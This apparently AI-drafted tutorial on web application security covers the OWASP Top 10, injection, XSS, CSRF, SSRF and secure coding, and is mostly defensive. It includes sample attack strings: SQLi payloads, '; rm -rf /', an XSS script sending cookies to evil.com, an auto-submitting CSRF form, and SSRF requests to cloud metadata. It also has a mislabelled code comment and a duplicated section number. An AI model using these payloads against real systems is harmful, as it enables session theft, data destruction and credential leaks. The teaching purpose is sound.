---
id: cs-008
title: "Application Security: OWASP Top 10, Injection, and Secure Coding"
domain: cybersecurity
subdomain: application_security
abstract: "Web application security: OWASP Top 10 vulnerabilities (injection, broken authentication, sensitive data exposure, XXE, broken access control, security misconfiguration, XSS, insecure deserialization, vulnerable components, logging failures), secure coding practices, input validation, output encoding, and API security."
keywords: [OWASP Top 10, injection, XSS, CSRF, secure coding, input validation, API security, broken access control]
agent: agent_security_graphics
created: 2026-11-24
updated: 2026-11-25
version: 0.2
sources: ["OWASP Top 10 2021", "OWASP ASVS", "OWASP Cheat Sheet Series", "PortSwigger Web Security Academy", "RFC 6749 OAuth"]
evidence_class: widely_accepted_practice
related: [cs-005, cs-003, cs-015]
status: DRAFT COMPLETE
corpus_id: computer_science
corpus_path: complete_fields/cs_main/34_CYBERSECURITY/08_application_security.md
document_type: document
last_reviewed: 2026-11-25
---

# Application Security

Web applications are the most exposed attack surface — directly accessible to attackers worldwide. The OWASP Top 10 catalogs the most critical risks; this treatise covers each plus secure coding fundamentals.

## 1. OWASP Top 10 (2021)

### A01: Broken Access Control

Users accessing resources beyond their authorization — the #1 risk.

- **IDOR/BOLA**: manipulating object identifiers (/api/users/123 → /api/users/456).
- **Privilege escalation**: accessing admin functions as regular user.
- **Path traversal**: ../etc/passwd file access.
- **Forced browsing**: accessing hidden/unauthenticated endpoints.
- **Defense**: deny by default, server-side authorization checks on every request, object-level authorization, rate limiting on enumeration.

### A02: Cryptographic Failures

Sensitive data exposed due to weak/missing encryption:

- **Cleartext transmission**: HTTP instead of HTTPS.
- **Weak algorithms**: MD5, SHA1, DES, RSA-1024 — use AES-256, SHA-256+, RSA-2048+.
- **Poor key management**: hardcoded keys, keys in code.
- **Insufficient entropy**: predictable tokens, weak random.
- **Defense**: TLS everywhere, vetted crypto libraries, proper key management (treatise 35).

### A03: Injection

Untrusted data interpreted as code — the classic vulnerability class.

- **SQL injection**: ' OR '1'='1 — parameterized queries/prepared statements are the fix.
- **NoSQL injection**: MongoDB $where, operator injection.
- **OS command injection**: ; rm -rf / in system calls.
- **LDAP/XPath injection**: filter manipulation.
- **Template injection**: SSTI in template engines.
- **Defense**: parameterized queries, input validation, least privilege DB accounts, ORMs (but ORMs don't prevent all injection).

### A04: Insecure Design

Flaws from design, not implementation — missing security controls, no threat modeling. Fix requires security requirements and threat modeling (treatise 02).

### A05: Security Misconfiguration

Default credentials, unnecessary features enabled, verbose error messages, missing security headers, cloud storage buckets public.

- **Defense**: hardening guides, automated config scanning, remove defaults, security headers (CSP, HSTS, X-Frame-Options).

### A06: Vulnerable and Outdated Components

Known CVEs in libraries/frameworks — dependencies, plugins. SCA scanning (treatise 05), SBOM, patch management.

### A07: Identification and Authentication Failures

Weak passwords, credential stuffing, session fixation, missing MFA. See treatise 03 for authentication deep-dive.

### A08: Software and Data Integrity Failures

Insecure deserialization, unsigned updates, CI/CD pipeline compromise, dependency confusion. Verify integrity — signatures, checksums, SLSA provenance.

### A09: Security Logging and Monitoring Failures

Insufficient logging of auth events, access failures, admin actions — attackers operate undetected. Log to centralized SIEM (treatise 16).

### A10: Server-Side Request Forgery (SSRF)

Server fetches attacker-controlled URL — cloud metadata endpoint (169.254.169.254), internal services. Defense: URL allowlists, block private IPs, network segmentation.

## 2. Cross-Site Scripting (XSS)

Malicious scripts injected into pages:

- **Stored XSS**: persistent — stored in database, served to users.
- **Reflected XSS**: in URL parameters, reflected immediately.
- **DOM XSS**: client-side JavaScript manipulation.
- **Defense**: output encoding (context-aware — HTML, JS, URL, CSS), Content Security Policy (CSP), input validation, sanitization libraries (DOMPurify).

## 3. Cross-Site Request Forgery (CSRF)

Trick authenticated users into performing unwanted actions — attacker site submits form to victim's authenticated session. Defense: CSRF tokens, SameSite cookies, custom headers.

## 4. Secure Coding Practices

- **Input validation**: whitelist > blacklist — validate type, length, format, range.
- **Output encoding**: encode for the specific context — never trust input.
- **Parameterized queries**: for all database access.
- **Error handling**: generic errors to users, detailed to logs — no stack traces/info leaks.
- **Secrets**: never hardcode — environment variables, vaults.
- **Dependencies**: minimize, keep updated, verify integrity.
- **Security headers**: CSP, HSTS, X-Content-Type-Options, X-Frame-Options.

## 5. API Security

APIs are the modern attack surface:

- **OWASP API Security Top 10**: BOLA, broken authentication, excessive data exposure, lack of resources/rate limiting, broken function-level authorization, mass assignment, SSRF, unsafe consumption of APIs.
- **Authentication**: OAuth 2.0/OIDC for user auth, API keys/mTLS for service auth, short-lived tokens.
- **Authorization**: object-level checks on every endpoint — BOLA is #1.
- **Rate limiting**: prevent abuse, brute force, DoS.
- **Input validation**: same rules as web apps — JSON schema validation.
- **GraphQL**: introspection disabled in production, query depth/complexity limits, persisted queries.

## 6. Summary

Application security centers on the OWASP Top 10: broken access control, crypto failures, injection, insecure design, misconfiguration, vulnerable components, auth failures, integrity failures, logging failures, SSRF. Secure coding — input validation, output encoding, parameterized queries, secrets management — prevents most issues. APIs need the same rigor: BOLA prevention, proper auth, rate limiting.

## 6. SQL Injection: Complete Analysis

SQL injection remains among the most dangerous vulnerability classes despite being well-understood for decades.

### 6.1 Attack mechanics

Consider this vulnerable code:

```python
query = "SELECT * FROM users WHERE username = '" + username + "'"
```

**Classic authentication bypass**: input `' OR '1'='1` produces:

```sql
SELECT * FROM users WHERE username = '' OR '1'='1'
```

`'1'='1'` is always true → returns all users → attacker logs in as first user (often admin).

**Union-based data extraction**: input `' UNION SELECT username, password FROM users --`:

```sql
SELECT * FROM users WHERE username = '' UNION SELECT username, password FROM users --'
```

Appends attacker-controlled columns to legitimate results — extracts data column by column using `LIMIT 1 OFFSET n` to enumerate rows.

**Blind SQLi**: when results aren't displayed, infer data via:
- **Boolean-based**: `' AND SUBSTRING(password,1,1)='a` → different response if true/false.
- **Time-based**: `'; WAITFOR DELAY '0:0:5'--` → measure response time.
- **Error-based**: trigger database errors that leak information in error messages.

### 6.2 Defense layers

1. **Parameterized queries** (primary): keep code and data separate — the database never interprets input as SQL.
2. **Input validation**: whitelist expected formats (usernames: alphanumeric; IDs: integers).
3. **Least privilege DB accounts**: application user shouldn't have `DROP TABLE` or access to other schemas.
4. **ORMs**: help but don't eliminate — raw SQL fragments, `LIKE` patterns, `ORDER BY` still injectable.
5. **WAF**: virtual patching — detects SQLi patterns, blocks malicious requests.
6. **Error handling**: generic errors to users — don't leak SQL syntax, table names, or stack traces.

### 6.3 Worked example — parameterized vs. concatenated

```python
# VULNERABLE — Python
cursor.execute("SELECT * FROM users WHERE id = " + user_id)

# SAFE — parameterized
cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))

# VULNERABLE — dynamic sorting (can't parameterize column names)
query = "SELECT * FROM users ORDER BY " + sort_column

# SAFE — whitelist allowed columns
ALLOWED_SORTS = {"name": "name", "date": "created_at", "email": "email"}
sort_col = ALLOWED_SORTS.get(sort_column, "name")
query = f"SELECT * FROM users ORDER BY {sort_col}"
```

The `ORDER BY` case shows why validation matters even with parameterization — some SQL elements can't be parameterized.

## 7. Cross-Site Scripting (XSS) Complete Analysis

XSS injects malicious JavaScript into pages viewed by other users — session theft, credential phishing, defacement, malware distribution.

### 7.1 XSS types

**Stored XSS** (persistent): malicious script stored in database — comments, usernames, bio fields. Served to every user who views the content. Highest impact — no user interaction needed beyond viewing.

Example: comment field accepts `<script>fetch('https://evil.com/steal?c='+document.cookie)</script>` → stored in DB → served to all users → session cookies stolen.

**Reflected XSS**: malicious script in URL parameter — reflected in response immediately. Requires user to click crafted link.

Example: `https://app.com/search?q=<script>alert(document.cookie)</script>` → search results page reflects `q` unsanitized → script executes.

**DOM XSS**: client-side JavaScript reads URL/hash and writes to DOM without sanitization.

Example: `https://app.com/#<img src=x onerror=alert(1)>` → JavaScript does `element.innerHTML = location.hash` → script executes.

### 7.2 Defense in depth

1. **Output encoding** (primary): encode for the specific context — HTML, JS, URL, CSS.
2. **Input validation**: whitelist expected formats — reject `<script>`, event handlers.
3. **Content Security Policy (CSP)**: restrict script sources — `script-src 'self'` blocks inline scripts and external domains.
4. **Sanitization libraries**: DOMPurify for HTML, framework auto-escaping.
5. **HttpOnly cookies**: session cookies not accessible to JavaScript — limits XSS impact even if executed.
6. **Subresource Integrity (SRI)**: verify CDN scripts haven't been tampered with.

### 7.3 CSP example

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-abc123'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self' https://api.example.com
```

- `default-src 'self'`: only load resources from same origin.
- `script-src 'nonce-abc123'`: only scripts with matching nonce attribute execute — blocks injected scripts.
- `connect-src`: restrict API calls to trusted domains.

## 8. CSRF Complete Analysis

Cross-Site Request Forgery tricks authenticated users into performing unwanted actions — attacker site submits form to victim's authenticated session.

**Attack scenario**:
1. Victim logged into `bank.com` — session cookie stored.
2. Victim visits `evil.com` — page contains `<form action="https://bank.com/transfer" method="POST"><input name="to" value="attacker"><input name="amount" value="1000"></form><script>document.forms[0].submit()</script>`.
3. Browser sends POST to `bank.com` with victim's session cookie → transfer executes.

**Why it works**: browsers automatically include cookies with cross-site requests — the server can't distinguish legitimate from forged requests.

**Defenses**:

1. **CSRF tokens**: server generates unique token per session, embeds in forms, validates on submission. Token must be unpredictable and tied to session.
2. **SameSite cookies**: `SameSite=Strict` or `Lax` — browser doesn't send cookies on cross-site requests. Modern browsers default to `Lax`.
3. **Custom headers**: require `X-Requested-With` or similar — browsers don't send custom headers on simple cross-site requests without CORS preflight.
4. **Verify Origin/Referer**: check request origin matches expected domain.
5. **Re-authentication**: require password/MFA for sensitive operations.

## 9. Insecure Deserialization

When applications deserialize untrusted data, attackers can execute arbitrary code by crafting malicious serialized objects.

**Java example**: `ObjectInputStream.readObject()` on attacker-controlled bytes → gadget chain executes commands. Libraries like CommonsCollections provide gadgets.

**Python example**: `pickle.loads()` on untrusted data → arbitrary code execution via `__reduce__` method.

**PHP example**: `unserialize()` on user input → object injection → code execution via magic methods.

**Defenses**:
- Never deserialize untrusted data — use JSON, XML, or protobuf instead.
- If serialization required, use allowlists of permitted classes.
- Sign serialized data to verify integrity.
- Keep serialization libraries updated — gadget chains get patched.

## 10. Server-Side Request Forgery (SSRF) Deep Dive

SSRF forces the server to make requests to attacker-controlled destinations — internal services, cloud metadata, localhost.

**Attack vectors**:
- URL parameters: `?url=http://169.254.169.254/latest/meta-data/` (AWS metadata)
- Webhooks: `?callback=http://internal-service/admin`
- File imports: `?import=http://localhost:8080/internal`
- Image proxies: `?image=http://169.254.169.254/`

**Cloud metadata exploitation**: AWS/GCP/Azure expose instance metadata at link-local addresses — SSRF to these endpoints leaks credentials, user data, network config.

**Defense layers**:
1. **URL allowlisting**: only permit expected domains/paths.
2. **Block private IPs**: reject requests to RFC1918 (10.x, 172.16.x, 192.168.x), loopback (127.x), link-local (169.254.x).
3. **Network segmentation**: application servers can't reach internal services directly.
4. **Egress filtering**: firewall blocks outbound to unexpected destinations.
5. **DNS rebinding protection**: validate resolved IP, not just hostname.
6. **Metadata endpoint hardening**: require special headers (IMDSv2 for AWS), disable where unneeded.

## 11. Mass Assignment and Excessive Data Exposure

**Mass assignment** (Rails, Django, Laravel): frameworks auto-bind request parameters to model attributes — attacker adds `is_admin=true` to registration request → privilege escalation.

```python
# VULNERABLE — Rails
@user = User.new(params[:user])  # binds ALL params including role

# SAFE — explicit strong parameters
@user = User.new(user_params)
def user_params
  params.require(:user).permit(:name, :email, :password)
end
```

**Excessive data exposure**: API returns more data than needed — full user object including password hash, internal IDs, admin flags. Client displays subset but attacker sees all.

```json
// VULNERABLE — returns everything
{"id": 1, "name": "Alice", "email": "alice@example.com", "password_hash": "$2b$12$...", "role": "admin", "ssn": "123-45-6789"}

// SAFE — explicit field selection
{"id": 1, "name": "Alice", "email": "alice@example.com"}
```

**Defense**: explicit DTOs/serializers, never return ORM objects directly, audit API responses for sensitive fields.

## 12. API Security Specifics

APIs have unique attack surfaces beyond web apps:

**BOLA/IDOR** (OWASP API #1): object-level authorization — `/api/users/123` → `/api/users/456` accesses another user's data. Fix: verify authenticated user owns/can access the specific object on every request.

**Broken authentication**: weak API keys, JWT validation flaws, missing rate limiting on auth endpoints.

**Excessive data exposure**: APIs return full objects — filter to minimum necessary fields.

**Lack of resources/rate limiting**: brute force, DoS via expensive queries, enumeration attacks.

**GraphQL-specific**:
- Introspection enabled in production → schema disclosure.
- No query depth/complexity limits → DoS via nested queries.
- Persisted queries → allowlist approved queries only.
- Field-level authorization → check permissions per field, not just per query.

**gRPC/protobuf**:
- Reflection enabled → service discovery.
- No built-in auth → implement interceptors for authn/authz.
- Streaming abuse → rate limit message counts, not just request counts.

## 13. Security Headers Reference

```http
# Prevent clickjacking
X-Frame-Options: DENY

# Force HTTPS
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload

# Prevent MIME sniffing
X-Content-Type-Options: nosniff

# Content Security Policy
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-...'; style-src 'self' 'unsafe-inline'

# Referrer policy
Referrer-Policy: strict-origin-when-cross-origin

# Permissions policy (formerly Feature-Policy)
Permissions-Policy: camera=(), microphone=(), geolocation=()
```

## 14. Exercises

1. **SQLi detection**: Given a login form, write three SQLi payloads to test for (a) authentication bypass, (b) union-based extraction, (c) time-based blind. Explain what each reveals.
2. **XSS hunt**: Find XSS in this code: `element.innerHTML = userInput` where `userInput` comes from URL hash. What's the fix?
3. **CSRF design**: Design CSRF protection for a SPA using JWT in localStorage. Why doesn't SameSite help? What tokens/headers work?
4. **SSRF exploitation**: Your app has `?image_url=` parameter that fetches and displays images. How do you exploit it to read AWS metadata? Write the request.
5. **API audit**: Review this API endpoint for security issues:
   ```python
   @app.route('/api/users/<int:user_id>')
   def get_user(user_id):
       user = db.query(User).get(user_id)
       return jsonify(user.__dict__)
   ```

## 15. Further Reading

- OWASP Top 10 2021 — the canonical web vulnerability list.
- OWASP ASVS (Application Security Verification Standard) — testable security requirements.
- OWASP Cheat Sheet Series — secure coding guidance per vulnerability.
- "The Web Application Hacker's Handbook" by Stuttard & Pinto.
- PortSwigger Web Security Academy — free interactive labs.
- "API Security in Action" by Neil Madden.
- "Black Hat GraphQL" by Dolev Farhi & Nick Aleks — GraphQL-specific attacks.

## 16. Authentication and Session Security

Application-layer authentication has unique vulnerabilities beyond credential strength.

**Session fixation**: attacker obtains valid session ID, tricks victim into using it, victim authenticates → attacker's known ID now bound to victim's session. Fix: regenerate session ID on login.

**Session hijacking**: steal session token via XSS, network sniffing, or malware. Defenses: HttpOnly+Secure+SameSite cookies, TLS, short lifetimes, IP/user-agent binding (limited value).

**Credential stuffing**: automated login attempts using breached username/password pairs — millions of accounts compromised via credential reuse. Defenses: rate limiting, MFA, breached-password screening, anomaly detection.

**Brute force**: systematic password guessing — mitigated by rate limiting, account lockout, CAPTCHA, progressive delays. But lockout enables DoS — prefer rate limiting over hard lockout.

**Password reset flaws**: predictable tokens, token reuse, no expiry, no notification, host header injection → password reset poisoning. Secure reset: cryptographically random tokens, single-use, short expiry, notify user, validate host header.

**Multi-factor bypass**: SIM-swap (SMS), push fatigue (approve repeatedly until user gives in), session cookie theft after MFA, OAuth token theft. Phishing-resistant MFA (WebAuthn/FIDO2) is the real fix.

## 17. File Upload Vulnerabilities

File uploads are a rich attack surface — unrestricted uploads enable RCE, stored XSS, path traversal.

**Attack vectors**:
- **Web shell upload**: upload `.php`, `.jsp`, `.asp` file → execute commands via web server.
- **Double extension**: `shell.php.jpg` — server validates `.jpg` but executes `.php`.
- **Content-type spoofing**: `Content-Type: image/jpeg` header but actual content is PHP.
- **Path traversal**: filename `../../etc/passwd` or `../../var/www/html/shell.php`.
- **Polyglot files**: valid image + valid script — passes image validation, executes as script.
- **XXE via file**: upload SVG/XML with external entity → SSRF/file read.

**Defense layers**:
1. **Whitelist file types**: only allow expected types (images: jpg/png/gif).
2. **Validate content, not just extension**: check magic bytes/file signatures.
3. **Rename files**: generate random filenames — don't trust user-provided names.
4. **Store outside web root**: uploaded files shouldn't be directly executable.
5. **Scan uploads**: antivirus, content disarm and reconstruction (CDR).
6. **Serve with correct Content-Type**: `Content-Disposition: attachment` for downloads.
7. **Size limits**: prevent DoS via huge uploads.

## 18. Business Logic Vulnerabilities

Business logic flaws bypass technical controls — they exploit how the application is *supposed* to work.

**Examples**:
- **Price manipulation**: change `price=100` to `price=0.01` in request — server trusts client value.
- **Quantity abuse**: order -1 items → negative total → store credit.
- **Race conditions**: concurrent requests exploit TOCTOU — redeem coupon twice, transfer money twice.
- **Workflow bypass**: skip approval step by directly calling final endpoint.
- **Referral abuse**: create fake accounts to claim referral bonuses.
- **Coupon stacking**: apply multiple coupons when only one allowed.

**Detection**: business logic flaws require understanding intended behavior — automated scanners miss them. Manual testing, code review, and threat modeling identify them.

**Defense**: server-side validation of all business rules, idempotency for financial operations, rate limiting, anomaly detection on unusual patterns.

## 19. Client-Side Security

Modern web apps shift logic to client-side — new attack surface.

**DOM-based vulnerabilities**:
- **DOM XSS**: `element.innerHTML = location.hash` → script injection.
- **DOM clobbering**: HTML elements overwrite JavaScript variables — `id="config"` overwrites `window.config`.
- **Prototype pollution**: `__proto__` manipulation → object property injection → RCE in some frameworks.

**Client-side storage**:
- **localStorage/sessionStorage**: accessible to JavaScript — XSS can steal tokens, sensitive data.
- **IndexedDB**: larger storage, same XSS risk.
- **Cookies**: HttpOnly prevents JS access but CSRF risk remains.

**Third-party scripts**: supply chain risk — compromised CDN script affects all sites using it. Mitigate with SRI, CSP, self-hosting critical scripts.

**Browser security features**: SameSite cookies, CSP, Trusted Types, COOP/COEP/CORP — leverage browser built-in protections.

## 20. Mobile Application Security

Mobile apps face unique challenges:

**Platform differences**:
- **iOS**: App Transport Security (ATS) enforces HTTPS, Keychain for secrets, code signing.
- **Android**: exported components, deep links, WebView security, permissions model.

**Common mobile vulnerabilities**:
- Insecure data storage (plaintext in SharedPreferences, NSUserDefaults)
- Weak cryptography (hardcoded keys, ECB mode)
- Insecure communication (HTTP, certificate pinning bypass)
- Reverse engineering (decompile APK/IPA, extract secrets)
- Jailbreak/root detection bypass
- Deep link abuse (intent hijacking, URL scheme hijacking)

**Defense**: certificate pinning, obfuscation (limited value), RASP (Runtime Application Self-Protection), secure enclave/keystore for keys, anti-tampering, root/jailbreak detection.

## 21. Exercises (Continued)

6. **Session attack**: Your app uses session cookies without `HttpOnly` or `SameSite`. Write an exploit for session hijacking via XSS. How do you fix it?
7. **File upload**: Design secure file upload for a profile picture feature. What validations, what storage, what serving headers?
8. **Business logic**: Your e-commerce site allows coupon codes. Design tests to find coupon stacking, negative quantity, and race condition exploits.
9. **DOM XSS**: Find DOM XSS in this code: `document.getElementById('output').innerHTML = new URLSearchParams(location.search).get('q')`. Fix it.
10. **Mobile audit**: Audit a mobile app's security — what do you check? How do you test for insecure storage, weak crypto, and reverse engineering?
